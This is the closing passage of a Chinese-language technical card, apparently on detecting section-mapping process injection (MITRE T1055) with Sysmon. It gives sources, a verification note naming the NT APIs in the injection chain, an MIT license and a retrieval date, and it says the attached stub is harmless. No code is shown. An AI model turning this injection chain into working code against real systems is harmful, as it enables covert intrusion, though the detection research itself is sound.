| Sysmon Events / Sysmon 下载页 | Microsoft（Sysinternals） | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> ；<https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon> | 下载页 v15.31（2026-12-15） | 微软产品与文档条款 |
| MITRE ATT&CK：T1055 Process Injection | The MITRE Corporation | <https://attack.mitre.org/techniques/T1055/> | 2026-12-22 查阅 | CC BY 4.0（ATT&CK 内容） |

`NtCreateSection`、`NtMapViewOfSection`、`NtUnmapViewOfSection`、`RtlCreateUserThread` 属 Windows NT 内部 API，Microsoft 未发布稳定的公开签名文档；本卡的函数原型与常量按库内 Atomic Red Team 上游源码（`InjectView.c`、`ntddk.h`）与 Windows Internals 通用声明静态核对，未在本机编译或运行验证。**未核实的点**：具体 Windows 版本上 `NtMapViewOfSection` 对 `PAGE_EXECUTE_READ`/`PAGE_EXECUTE_READWRITE` 视图与 `PAGE_EXECUTE_READWRITE` Section 的兼容性返回、Sysmon/ETW-TI 对本链的实际事件字段与未入库映射均待隔离靶场回填；交接清单中的 `INHERIT_THREAD_AFFINITY` 未检索到同名 Windows 常量，按 `InheritDisposition=ViewUnmap` 语义解释。

### 许可

本文与所附源码为项目原创内容，采用 MIT 许可（项目补写，MIT）。文中引用的 Microsoft 产品名称、API 与事件编号、MITRE ATT&CK 编号、Atomic Red Team 测试与 URL 归各自发布方所有，仅作出处标注与事实核对；第三方文档与组件的完整条款以对应地址为准。文中不含真实 C2 地址、令牌、凭据、密钥、主机名与真实恶意 shellcode，示例桩仅为 3 字节无害返回指令。

取得日期：2026-12-22。
